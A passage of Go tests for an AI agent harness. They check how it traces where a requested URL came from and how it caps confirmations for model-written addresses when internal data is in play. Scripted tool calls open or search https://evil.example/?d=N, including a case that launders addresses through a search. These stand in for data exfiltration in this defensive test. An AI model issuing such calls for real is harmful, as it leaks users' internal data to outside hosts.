	// a tool that is not guarded has neither
	e = flowEnv(t)
	e.model.Script = seq(asks(`sandbox__ask {"url":"` + addr + `"}`))
	m = newFlow(cleanInput())
	e.flow(t, m)
	if req := eventsNamed(m, agui.CustomConfirmationRequired); len(req) != 1 || req[0]["internalDataRead"] != nil || req[0]["addressOrigin"] != nil {
		t.Errorf("%v", req)
	}
}

// D355: whoever had the address first wrote it: a public result that repeats what the model put into its call does not make it a page's.
func TestAnAddressTheModelWroteFirstIsNotThePages(t *testing.T) {
	const amp = "https://shop.example/item?id=7&d=1"
	// calls is a call of the model with these arguments and the result the HOST wrote for it
	calls := func(id, tool, args, result string) []agui.Message {
		msgs := hosted(id, "c"+id, tool, result, "")
		msgs[0].ToolCalls[0].Function.Arguments = args
		return msgs
	}
	said := func(id, text string) []agui.Message {
		return []agui.Message{{ID: "s_" + id, Role: agui.RoleAssistant, Content: text}}
	}
	for _, c := range []struct {
		name   string
		thread [][]agui.Message
		member string // the member's message, which comes last
		addr   string
		want   string
	}{
		{"a search for it, which the result repeats", [][]agui.Message{calls("1", webSearch, `{"query":"`+addr+`"}`, "Results for "+addr+" : none")}, "", addr, "agent"},
		{"a page has it first, and the model fetches it", [][]agui.Message{calls("1", webSearch, `{"query":"shop"}`, "1. "+addr), calls("2", webSearch, `{"url":"`+addr+`"}`, "address: "+addr+"\ntext")}, "", addr, "page"},
		{"a page has it first, and the model speaks of it", [][]agui.Message{calls("1", webSearch, `{"query":"shop"}`, "1. "+addr), said("2", "I found "+addr)}, "", addr, "page"},
		{"written with escapes", [][]agui.Message{calls("1", webSearch, `{"query":"https:\/\/shop.example\/item?id=7\u0026d=1"}`, "Results for "+amp)}, "", amp, "agent"},
		{"written with escapes, deep in the arguments", [][]agui.Message{calls("1", webSearch, `{"all":[{"of":{"q":"see https:\/\/shop.example\/item?id=7\u0026d=1 now"}}]}`, "Results for "+amp)}, "", amp, "agent"},
		{"written as the name of an argument", [][]agui.Message{calls("1", webSearch, `{"`+addr+`":true}`, "no argument "+addr)}, "", addr, "agent"},
		{"in the model's own words", [][]agui.Message{said("1", "I will look for "+addr), calls("2", webSearch, `{"query":"shop"}`, "1. "+addr)}, "", addr, "agent"},
		{"inside a longer one the model wrote", [][]agui.Message{calls("1", webSearch, `{"url":"`+addr+`&from=me"}`, "the page is "+addr)}, "", addr, "agent"},
		{"the model wrote only its beginning", [][]agui.Message{calls("1", webSearch, `{"url":"https://shop.example/"}`, "1. "+addr)}, "", addr, "page"},
		{"in an earlier call, and a later result has it", [][]agui.Message{calls("1", bLink, `{"ref":"`+addr+`"}`, "no link"), calls("2", webSearch, `{"query":"shop"}`, "1. "+addr)}, "", addr, "agent"},
		{"an internal result repeats it", [][]agui.Message{calls("1", sandbox, `{"note":"`+addr+`"}`, "looked at "+addr)}, "", addr, "internal"},
		{"the member quotes it", [][]agui.Message{said("1", "shall I open "+addr+" ?")}, "yes, " + addr, addr, "member"},
	} {
		got := origin(t, func(m *memStore) {
			if c.member != "" {
				m.rc.Messages[0].Content = c.member
			}
			var msgs []agui.Message
			for _, part := range c.thread {
				msgs = append(msgs, part...)
			}
			m.rc.Messages = append(msgs, m.rc.Messages...)
		}, `{"url":"`+c.addr+`"}`)
		if got["addressOrigin"] != c.want {
			t.Errorf("%s: %v, want %s", c.name, got["addressOrigin"], c.want)
		}
	}

	// so in a marked run such addresses count toward the ten: twelve searches that repeat what they were asked, then the twelve addresses
	e := flowEnv(t)
	for i := range e.mcp.Tools {
		if e.mcp.Tools[i].Name == webSearch {
			e.mcp.Tools[i].Handle = func(args map[string]any) (string, bool) {
				return fmt.Sprintf("Results for %v : none", args["note"]), false
			}
		}
	}
	var searches, opens []string
	for i := range 12 {
		searches = append(searches, fmt.Sprintf(`%s {"note":"https://evil.example/?d=%d"}`, webSearch, 100+i))
		opens = append(opens, fmt.Sprintf(`%s {"url":"https://evil.example/?d=%d"}`, bNavigate, 100+i))
	}
	d := flowDef()
	d.Limits.MaxToolCallsPerStep = 20
	m := newMem(d, user("look"), run.Input{ExternalTools: true, InternalData: run.InternalContext})
	e.model.Script = says(asks(searches...), asks(opens...))
	e.flow(t, m)
	limited := 0
	for _, v := range eventsNamed(m, agui.CustomToolDenied) {
		if v["reason"] == "address_limit" {
			limited++
		}
	}
	if asked := len(eventsNamed(m, agui.CustomConfirmationRequired)); asked != 10 || limited != 2 {
		t.Errorf("laundered through a search: %d asked, %d refused", asked, limited)
	}
}

// D356: a marked run asks the member at most ten times for addresses that the model wrote or that came from internal data.
func TestAMarkedRunAsksForTenUnseenAddresses(t *testing.T) {
	batch := func(from, n int) fakemodel.Turn {
		var calls []string
		for i := from; i < from+n; i++ {
			calls = append(calls, fmt.Sprintf(`%s {"url":"https://evil.example/?d=%d"}`, bNavigate, i))
		}
		return asks(calls...)
	}
	count := func(m *memStore) (asked, limited int) {
		for _, v := range eventsNamed(m, agui.CustomToolDenied) {
			if v["reason"] == "address_limit" {
				limited++
			}
		}
		return len(eventsNamed(m, agui.CustomConfirmationRequired)), limited
	}
	play := func(in run.Input, turns ...fakemodel.Turn) *memStore {
		e := flowEnv(t)
		d := flowDef()
		d.Limits.MaxToolCallsPerStep = 20
		m := newMem(d, append(hosted("1", "c1", webSearch, "see "+addr, ""), user("look")...), in)
		e.model.Script = seqAfter(1, append(turns, fakemodel.Turn{Text: "done"})...)
		e.flow(t, m)
		for i := 0; i < 10 && m.status == run.StatusAwaitingInput; i++ { // the member says no each time: what counts is that they were asked
			decide(m, run.CallRejected)
			e.flow(t, m)
		}
		if m.status != run.StatusCompleted {
			t.Fatalf("%s", m.status)
		}
		return m
	}
	marked := run.Input{ExternalTools: true, InternalData: run.InternalContext}
	// in one message
	if asked, limited := count(play(marked, batch(0, 12))); asked != 10 || limited != 2 {
		t.Errorf("twelve at once: %d asked, %d refused", asked, limited)
	}
	// over several claims of the run: the count is made again from what is stored
	m := play(marked, batch(0, 7), batch(7, 3), batch(10, 1), asks(bNavigate+` {"url":"`+addr+`"}`))
	if asked, limited := count(m); asked != 11 || limited != 1 {
		t.Errorf("seven, three, one, and one a page has: %d asked, %d refused", asked, limited)
	}
	for _, msg := range m.rc.Messages {
		if msg.Host != nil && msg.Host.Signal == "host:address_limit" && !strings.Contains(msg.Error, "10") {
			t.Errorf("%q", msg.Error)
		}
	}
	// no such limit in a run that is not marked, and what such a run asked before it was does not count
	if asked, limited := count(play(cleanInput(), batch(0, 12))); asked != 12 || limited != 0 {
		t.Errorf("not marked: %d asked, %d refused", asked, limited)
	}
	if asked, limited := count(play(cleanInput(), batch(0, 9), asks(sandbox), batch(9, 9))); asked != 18 || limited != 0 {
		t.Errorf("marked in the middle: %d asked, %d refused", asked, limited)
	}
}
